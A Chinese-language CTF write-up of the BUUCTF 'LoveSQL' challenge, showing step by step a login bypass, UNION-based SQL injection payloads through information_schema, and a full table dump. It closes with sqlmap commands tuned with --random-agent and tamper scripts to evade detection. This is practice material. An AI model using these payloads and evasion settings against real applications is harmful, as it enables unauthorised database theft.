---
title: "【WEB】buuctf修仙-lovesql"
date: 2026-12-16 16:10:00
tags:
  - CTF
  - web
  - SQL注入
  - sqlmap
categories: buuctf-CTF-web
---
## 三、[极客大挑战 2019]LoveSQL

### 题目信息

| 项 | 内容 |
|---|---|
| 分类 / 分值 | WEB / 1 分 |
| 考点 | UNION 注入、information_schema 导航、拖库 |
| 靶机 | `uwrresryelpwxhp63q7u6mmxr4.env.ctf2.wetolink.com`（已销毁） |
| 页面提示 | "用 sqlmap 是没有灵魂的" + "这群该死的黑客，竟然这么快就找到了我的 flag，这次我把它们放在了那个地方，哼哼！" |

### 解题思路

本系列前作 [极客大挑战 2019]EasySQL 用万能密码 `1' or 1=1#` 就直接吐 flag，"这么快找到的 flag"指的就是上一代。这一代把 flag 挪进了**数据库表里**——万能密码只能登录（给你看个密码哈希当诱饵），必须走 union 注入逐层 dump 才能拿到，叙事和考点是咬合的。

### 解题过程

**1. 万能密码过登录，拿到的只是诱饵**

```
POST /check.php   username=admin' or '1'='1&password=1234
→ Login Success!
  Hello admin!
  Your password is '13c285faee56388b13df2d0243da2b9c'
```

**2. 定列数**

```
username=admin' union select 1,2#
→ The used SELECT statements have a different number of columns   ← 列数不对
username=admin' union select 1,2,3#
→ Login Success!（但回显还是 admin 的哈希）
```

**3. 本题最大的坑：union 行被左侧命中行"顶掉"**

`admin' union select 1,2,3#` 的左边那句 `WHERE username='admin'` **本身命中了真实的 admin 行**，`fetch_assoc` 取的是第一行，union 塞进去的值永远不显示。换成查不到的用户名，让左边 select 落空：

```
username=x' union select 1,2,3#
→ Login Success!
  Hello 2！
  Your password is '3'
```

回显位确定：第 2 列（Hello 后）、第 3 列（password is 里）。

**4. 爆库、表**

```
username=' union select 1,2,(select group_concat(table_name) from information_schema.tables where table_schema=database())#
→ geekuser,l0ve1ysq1
```

表名 `l0ve1ysq1` 谐音 **LoveSQL**，出题人把藏宝点写在了表名里。

**5. 爆字段**

```
username=' union select 1,2,(select group_concat(column_name) from information_schema.columns where table_name='l0ve1ysq1')#
→ id,username,password
```

**6. 拖全表（0x7c = "|" 当分隔符，避免引号）**

```
username=' union select 1,2,(select group_concat(username,0x7c,password) from l0ve1ysq1)#
→ cl4y|wo_tai_nan_le,glzjin|glzjin_wants_a_girlfriend,Z4cHAr7zCr|biao_ge_dddd_hm,
  0xC4m3l|linux_chuang_shi_ren,Ayrain|a_rua_rain,Akko|yan_shi_fu_de_mao_bo_he,
  fouc5|cl4y,...,leixiao|Syc_san_da_hacker,
  flag|CTF2{36d17725-6723-40c6-b2a9-c40cc3cca42c}
```

### Flag

```
CTF2{36d17725-6723-40c6-b2a9-c40cc3cca42c}
```

### 附加：sqlmap 全负的排障复盘（本题用 sqlmap 失败的完整分析）

**现象**：

```
sqlmap -u "<靶机>/check.php?username=1&password=1" -p username --batch --dbms=MySQL --technique=UE --level=2 --risk=2 --dump-all --exclude-sysdbs --threads=4
→ GET parameter 'username' does not seem to be injectable（13 秒全负）
```

**实测三连定位真因**：

| 请求 | 结果 | 说明 |
|---|---|---|
| `?username=1&password=1` | `NO,Wrong username password！！！` | 基线正常，环境活着 |
| `1' AND EXTRACTVALUE(2810,CONCAT(0x7e,version()))-- -` | `XPATH syntax error: '~10.3.18-MariaDB'` | **sqlmap 同款 payload 手发完全通**（`--dbms=MySQL` 时 sqlmap 注释就是 `-- -`） |
| `1' UNION ALL SELECT NULL,NULL,NULL-- `（裸 `-- ` 结尾） | SQL 语法错误 | 后端把参数**尾部空格 trim 掉**，`--` 不再是注释 |

**结论**：payload 本身能通、注入百分百存在，sqlmap 全负是因为它的请求指纹（默认 UA `sqlmap/1.6.x`）被平台边缘节点识别后返回固定页；叠加环境 trim 尾部空格的坑。修复与预防：

```
# 每次换靶机的万能第一条命令（两段式）
sqlmap -u "<URL>" --batch --flush-session --random-agent --dbs
# 确认能注后，再一条到底
sqlmap -u "<URL>" -p <参数> --batch --dbms=MySQL --random-agent --technique=UE --dump-all --exclude-sysdbs --threads=4
```

**sqlmap 参数认知纠偏**：

| 参数 | 真实行为 |
|---|---|
| `--batch` | 只是"全默认答案"，**不 dump 任何数据** |
| `-a` / `--all` | 只收集元信息（库表字段列表、账号哈希），**不拉表内容** |
| `--dbs` | 只列库名 |
| `--dump-all --exclude-sysdbs` | 真正"一条命令到底"，跳过系统库 |
| `--flush-session` | 清缓存；**靶机域名一变必须加**，否则读到旧结果 |
| `--tamper=randomcase` | UA 换了还不行时，防 payload 指纹识别 |
